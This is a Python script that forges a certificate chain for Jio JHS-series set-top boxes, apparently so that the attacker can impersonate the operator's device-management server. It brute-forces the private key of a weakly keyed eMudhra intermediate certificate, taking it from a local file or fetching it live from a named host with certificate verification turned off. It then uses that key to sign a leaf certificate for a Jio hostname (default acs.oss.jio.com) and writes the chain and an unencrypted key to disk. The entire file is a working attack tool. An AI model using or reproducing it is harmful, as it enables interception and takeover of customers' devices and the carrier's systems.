#!/usr/bin/env python3
"""
Re-mint forged_chain.pem for JHS-series Jio STBs (leaf + weak eMudhra G3B intermediate + leaf key).
Works offline using an existing local intermediate PEM (--int-pem forged_chain.pem), or fetches
live from dv-g3b-aaa-emudhra.we-have-a-problem.com:443 if online.
Requires: pip install cryptography
"""

import argparse
import datetime
import os
import re
import socket
import ssl
import subprocess
import sys

try:
    from cryptography import x509
    from cryptography.hazmat.primitives import hashes, serialization
    from cryptography.hazmat.primitives.asymmetric import ec
    from cryptography.x509.oid import NameOID
except ImportError:
    sys.exit("Missing dependency: run 'pip install cryptography'")

TEST_HOST = "dv-g3b-aaa-emudhra.we-have-a-problem.com"
TEST_PORT = 443
BASE_DIR = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))


def _aware(dt):
    return dt if dt.tzinfo else dt.replace(tzinfo=datetime.timezone.utc)


def _not_before(cert):
    val = getattr(cert, "not_valid_before_utc", None) or cert.not_valid_before
    return _aware(val)


def _not_after(cert):
    val = getattr(cert, "not_valid_after_utc", None) or cert.not_valid_after
    return _aware(val)


def load_pems_from_file(path):
    raw = open(path, "r", encoding="utf-8", errors="replace").read()
    blocks = re.findall(r"-----BEGIN CERTIFICATE-----\s+.*?\s+-----END CERTIFICATE-----", raw, re.S)
    return [x509.load_pem_x509_certificate(b.encode("utf-8")) for b in blocks]


def find_emudhra_intermediate_in_file(path):
    for cert in load_pems_from_file(path):
        # CA=true intermediate has a P-384 key matching a weak scalar d in 1..255
        pub = cert.public_key()
        if isinstance(pub, ec.EllipticCurvePublicKey) and pub.curve.name == "secp384r1":
            if recover_scalar(pub) is not None:
                return cert
    return None


def fetch_intermediate():
    ctx = ssl.create_default_context()
    ctx.check_hostname = False
    ctx.verify_mode = ssl.CERT_NONE
    try:
        with ctx.wrap_socket(
            socket.create_connection((TEST_HOST, TEST_PORT), timeout=15), server_hostname=TEST_HOST
        ) as s:
            if hasattr(s, "get_verified_chain"):
                chain = s.get_verified_chain()
                if chain and len(chain) >= 2:
                    return x509.load_der_x509_certificate(chain[1])
    except Exception:
        pass
    out = subprocess.run(
        ["openssl", "s_client", "-connect", f"{TEST_HOST}:{TEST_PORT}", "-servername", TEST_HOST, "-showcerts"],
        input="", capture_output=True, text=True, timeout=30, check=False,
    ).stdout
    certs = re.findall(r"-----BEGIN CERTIFICATE-----.*?-----END CERTIFICATE-----", out, re.S)
    if len(certs) < 2:
        raise RuntimeError(f"Could not fetch intermediate from {TEST_HOST}:{TEST_PORT}")
    return x509.load_pem_x509_certificate(certs[1].encode("utf-8"))


def recover_scalar(int_pub):
    target = int_pub.public_numbers()
    for d in range(1, 256):
        cand = ec.derive_private_key(d, ec.SECP384R1()).public_key().public_numbers()
        if cand.x == target.x and cand.y == target.y:
            return d
    return None


def mint_leaf(int_cert, int_key, host, nb, na):
    leaf_key = ec.generate_private_key(ec.SECP256R1())
    leaf = (
        x509.CertificateBuilder()
        .subject_name(
            x509.Name([
                x509.NameAttribute(NameOID.COUNTRY_NAME, "IN"),
                x509.NameAttribute(NameOID.ORGANIZATION_NAME, "Jio Platforms Ltd"),
                x509.NameAttribute(NameOID.ORGANIZATIONAL_UNIT_NAME, "RJIL"),
                x509.NameAttribute(NameOID.COMMON_NAME, host),
            ])
        )
        .issuer_name(int_cert.subject)
        .public_key(leaf_key.public_key())
        .serial_number(x509.random_serial_number())
        .not_valid_before(nb)
        .not_valid_after(na)
        .add_extension(x509.SubjectAlternativeName([x509.DNSName(host)]), critical=False)
        .add_extension(x509.BasicConstraints(ca=False, path_length=None), critical=True)
        .add_extension(
            x509.KeyUsage(
                digital_signature=True, content_commitment=False, key_encipherment=True,
                data_encipherment=False, key_agreement=False, key_cert_sign=False,
                crl_sign=False, encipher_only=False, decipher_only=False,
            ),
            critical=True,
        )
        .add_extension(x509.ExtendedKeyUsage([x509.oid.ExtendedKeyUsageOID.SERVER_AUTH]), critical=False)
        .sign(int_key, hashes.SHA384())
    )
    return leaf, leaf_key


def main():
    ap = argparse.ArgumentParser(description="Mint eMudhra forged_chain.pem for Jio JHS STBs")
    ap.add_argument("--host", default="acs.oss.jio.com")
    ap.add_argument("--out", default=os.path.join(BASE_DIR, "forged_chain.pem"))
    ap.add_argument("--int-pem", default=None, help="Local PEM file containing compromised eMudhra intermediate")
    ap.add_argument("--start", default=None, help="Leaf notBefore YYYY-MM-DD")
    ap.add_argument("--end", default=None, help="Leaf notAfter YYYY-MM-DD")
    args = ap.parse_args()

    int_cert = None
    if args.int_pem and os.path.exists(args.int_pem):
        int_cert = find_emudhra_intermediate_in_file(args.int_pem)
    elif os.path.exists(args.out):
        int_cert = find_emudhra_intermediate_in_file(args.out)

    if int_cert is None:
        print(f"[*] Fetching intermediate from {TEST_HOST}:{TEST_PORT}...")
        int_cert = fetch_intermediate()
    else:
        print(f"[*] Extracted compromised intermediate locally: {int_cert.subject.rfc4514_string()}")

    d = recover_scalar(int_cert.public_key())
    if d is None:
        sys.exit("[!] Could not recover scalar d in 1..255 from intermediate public key.")
    print(f"[+] Recovered weak P-384 scalar: d = {d}")
    int_key = ec.derive_private_key(d, ec.SECP384R1())

    int_nb = _not_before(int_cert)
    int_na = _not_after(int_cert)

    def parse_date(s, default):
        if not s:
            return default
        return datetime.datetime.strptime(s, "%Y-%m-%d").replace(tzinfo=datetime.timezone.utc)

    nb = parse_date(args.start, int_nb + datetime.timedelta(days=1))
    na = parse_date(args.end, int_na - datetime.timedelta(days=1))
    if not (int_nb <= nb < na <= int_na):
        sys.exit(f"[!] Leaf window {nb} -> {na} must fall inside intermediate validity {int_nb} -> {int_na}.")

    leaf, leaf_key = mint_leaf(int_cert, int_key, args.host, nb, na)
    int_cert.public_key().verify(leaf.signature, leaf.tbs_certificate_bytes, ec.ECDSA(hashes.SHA384()))

    lp = leaf.public_bytes(serialization.Encoding.PEM).decode("utf-8")
    ip = int_cert.public_bytes(serialization.Encoding.PEM).decode("utf-8")
    kp = leaf_key.private_bytes(
        serialization.Encoding.PEM,
        serialization.PrivateFormat.TraditionalOpenSSL,
        serialization.NoEncryption(),
    ).decode("utf-8")
    with open(args.out, "w", encoding="utf-8") as f:
        f.write(lp + ip + kp)
    print(f"[+] Wrote {args.out} (CN={args.host}, valid {nb.date()} -> {na.date()})")


if __name__ == "__main__":
    main()
